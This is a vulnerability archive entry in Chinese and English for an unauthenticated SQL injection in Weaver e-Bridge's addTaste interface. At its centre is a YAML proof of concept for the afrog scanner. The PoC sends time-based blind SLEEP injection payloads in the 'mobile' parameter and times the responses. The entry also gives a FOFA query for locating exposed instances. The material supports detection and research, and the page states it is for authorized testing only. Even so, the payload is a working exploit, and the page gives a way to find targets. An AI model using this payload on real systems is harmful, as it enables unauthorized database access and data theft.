---
title: 'weaver-ebridge-addTasteJsonp-sqli: Weaver e-Bridge addTasteJsonp SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: weaver-ebridge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ebridge-addTasteJsonp-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Vr5EEbWdPEQyIkw4wCNRgzYlyIeyTx-uoFud6FrQ_fYNdeT7ooVoJfXMhlQlufurdb-vmnQe4Q1qIPxaftniYzEnQMZCL6VHebac-eK67CNGBiwBng
references:
- https://www.wlaqsys.com/archives/12963
- https://github.com/ywe525/POC-2025/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3addTasteJsonp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3649153.html
- https://www.ddpoc.com/DVB-2024-8598.html
- https://www.secevery.com/toBugInfo?id=1868610744943951874
- https://cn-sec.com/archives/3624288.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20addTaste%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# weaver-ebridge-addTasteJsonp-sqli: Weaver e-Bridge addTasteJsonp SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vr5EEbWdPEQyIkw4wCNRgzYlyIeyTx-uoFud6FrQ_fYNdeT7ooVoJfXMhlQlufurdb-vmnQe4Q1qIPxaftniYzEnQMZCL6VHebac-eK67CNGBiwBng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver-ebridge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weaver e-Bridge system addTasteJsonp interface exists SQL injection vulnerability.Unauthenticated attackers can exploit SQL injection vulnerabilities to obtain information in the database.FOFA: app="泛微云桥e-Bridge"

## PoC

```yaml
id: weaver-ebridge-addTasteJsonp-sqli
info:
  name: Weaver e-Bridge addTasteJsonp SQL Injection
  author: ZacharyZcR
  severity: critical
  verified: true
  description: |
    Weaver e-Bridge system addTasteJsonp interface exists SQL injection vulnerability.
    Unauthenticated attackers can exploit SQL injection vulnerabilities to obtain information in the database.
    FOFA: app="泛微云桥e-Bridge"
  reference:
    - https://mp.weixin.qq.com/s/Ej26hywx4po4sj3dSAVI_Q
  tags: ecology,ebridge,sqli
  created: 2024/12/30

rules:
  r0:
    request:
      method: GET
      path: /taste/addTaste?company=1&userName=1&openid=1&source=1&mobile=1%27+AND+%28SELECT+8094+FROM+%28SELECT%28SLEEP%2810-%28IF%2818015%3E3469%2C0%2C4%29%29%29%29%29mKjk%29+OR+%27KQZm%27%3D%27REcX
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"msg":') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: GET
      path: /taste/addTaste?company=1&userName=1&openid=1&source=1&mobile=1%27+AND+%28SELECT+8094+FROM+%28SELECT%28SLEEP%286-%28IF%2818015%3E3469%2C0%2C4%29%29%29%29%29mKjk%29+OR+%27KQZm%27%3D%27REcX
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"msg":') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: GET
      path: /taste/addTaste?company=1&userName=1&openid=1&source=1&mobile=1%27+AND+%28SELECT+8094+FROM+%28SELECT%28SLEEP%2810-%28IF%2818015%3E3469%2C0%2C4%29%29%29%29%29mKjk%29+OR+%27KQZm%27%3D%27REcX
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"msg":') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: GET
      path: /taste/addTaste?company=1&userName=1&openid=1&source=1&mobile=1%27+AND+%28SELECT+8094+FROM+%28SELECT%28SLEEP%286-%28IF%2818015%3E3469%2C0%2C4%29%29%29%29%29mKjk%29+OR+%27KQZm%27%3D%27REcX
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"msg":') &&
      response.latency <= 8000 &&  
      response.latency >= 6000

expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_weaver-ebridge-addtastejsonp-sqli-weaver-e-bridge-addtastejsonp-sql-injection.yaml`](../../pocs/2025/2025_weaver-ebridge-addtastejsonp-sqli-weaver-e-bridge-addtastejsonp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ebridge-addTasteJsonp-sqli.yaml
- https://www.wlaqsys.com/archives/12963
- https://github.com/ywe525/POC-2025/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3addTasteJsonp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3649153.html
- https://www.ddpoc.com/DVB-2024-8598.html
- https://www.secevery.com/toBugInfo?id=1868610744943951874
- https://cn-sec.com/archives/3624288.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5%20e-Bridge%20addTaste%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
